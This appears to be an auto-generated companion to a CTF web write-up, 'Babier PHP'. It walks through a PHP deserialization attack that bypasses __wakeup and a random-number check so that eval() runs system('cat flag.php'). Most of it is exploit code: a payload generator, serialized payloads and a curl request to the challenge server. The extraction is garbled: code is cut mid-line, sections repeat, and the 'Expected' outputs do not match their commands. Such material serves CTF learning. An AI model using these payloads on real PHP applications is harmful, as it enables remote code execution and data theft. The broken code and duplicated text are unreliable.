# Babier PHP

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-B5FC4A45C322E467`
> Repository: siunam321/CTF-Writeups
> Original path: HKUST-Firebird-CTF-Competition-2025/Web/Babier-PHP/README.md
> Source: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/HKUST-Firebird-CTF-Competition-2025/Web/Babier-PHP/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `deserialization`
**Platform:** HKUST Firebird CTF Competition 2025
**Difficulty:** 

## Description

Solved by: @siunam 4 solves / 894 points Author: @ppcc Overall difficulty for me (From 1-10 stars): ★★★☆☆☆☆☆☆☆☆

## Concept

Solved by: @siunam 4 solves / 894 points Author: @ppcc Overall difficulty for me (From 1-10 stars): ★★★☆☆☆☆☆☆☆☆

## Objective

Reproduce the documented solution for Babier PHP and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Enumeration
- Exploitation
- Exploitation (command 2)
- Exploitation (command 3)

## Tools

curl

## Phases

### enumeration: Enumeration

Same as the last part, Baby PHP. Highly recommend you to read the [last part's writeup]() if you haven't done so. This time, other classes except A are different. Let's take a look at the modified class B: In magic method call, although the for loop check is a little bit different, the bypass method is exactly the same. However, magic method wakeup is causing us some troubles. According to its documentation, it said: Conversely, unserialize() checks for the presence of a function with the magic

```php
class B
{
    public $command;
    public $guess;
    public $random_number;
    public function __wakeup()
    {
        $this->command = "echo 'flag';";
    }

    public function __call($method, $args)
    {
        // You will get it eventually after the competition. 
        for ($i = 0; $i guess = random_int(0, getrandmax());
            if ($this->guess !== $this->random_number) {
                // echo "Incorrect guess: " . $this->guess . ""; // Also no more leaked random number
                return;
            }
        }
        eval($this->command);
    }
}
```

### exploitation: Exploitation

To bypass magic method wakeup, we need to first get our normal serialized payload: payload.php Then, we modify "A":1's 1 to be greater than 1: Flag: <REDACTED_FLAG>

```php
class = new B();
$a->class->command = "system('cat flag.php');";
$a->class->guess = 1;
$a->class->random_number = &$a->class->guess;

$serialized = serialize($a);
echo $serialized;
```

**Expected:** ┌[siunam♥Mercury]-(~/ctf/HKUST-Firebird-CTF-Competition-2025/Web/Babier-PHP)-[2025.01.13|17:53:15(HKT)]
└> php payload.php 
O:1:"A":1:{s:5:"class";O:1:"B":3:{s:7:"command";s:23:"system('cat flag.php');";s:5:"guess";i:1;s:13:"random_number";R:4;}}
[...]

### exploitation: Exploitation (command 2)

To bypass magic method wakeup, we need to first get our normal serialized payload: payload.php Then, we modify "A":1's 1 to be greater than 1: Flag: <REDACTED_FLAG>

```php
O:1:"A":1337:{s:5:"class";O:1:"B":3:{s:7:"command";s:23:"system('cat flag.php');";s:5:"guess";i:1;s:13:"random_number";R:4;}}
```

**Expected:** ┌[siunam♥Mercury]-(~/ctf/HKUST-Firebird-CTF-Competition-2025/Web/Babier-PHP)-[2025.01.13|17:53:15(HKT)]
└> php payload.php 
O:1:"A":1:{s:5:"class";O:1:"B":3:{s:7:"command";s:23:"system('cat flag.php');";s:5:"guess";i:1;s:13:"random_number";R:4;}}
[...]

### exploitation: Exploitation (command 3)

To bypass magic method wakeup, we need to first get our normal serialized payload: payload.php Then, we modify "A":1's 1 to be greater than 1: Flag: <REDACTED_FLAG>

```bash
┌[siunam♥Mercury]-(~/ctf/HKUST-Firebird-CTF-Competition-2025/Web/Babier-PHP)-[2025.01.13|17:54:46(HKT)]
└> curl --get http://phoenix-chal.firebird.sh:36011/ --data-urlencode "payload=O:1:\"A\":2:{s:5:\"class\";O:1:\"B\":3:{s:7:\"command\";s:23:\"system('cat flag.php');\";s:5:\"guess\";i:1;s:13:\"random_number\";R:4;}}"
```

**Expected:** ┌[siunam♥Mercury]-(~/ctf/HKUST-Firebird-CTF-Competition-2025/Web/Babier-PHP)-[2025.01.13|17:53:15(HKT)]
└> php payload.php 
O:1:"A":1:{s:5:"class";O:1:"B":3:{s:7:"command";s:23:"system('cat flag.php');";s:5:"guess";i:1;s:13:"random_number";R:4;}}
[...]

## Source

- Repository: `siunam321/CTF-Writeups`
- Path: `HKUST-Firebird-CTF-Competition-2025/Web/Babier-PHP/README.md`
- Commit: `da3d58ac75cd60100efc9c824c55750688cd238e`
- URL: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/HKUST-Firebird-CTF-Competition-2025/Web/Babier-PHP/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
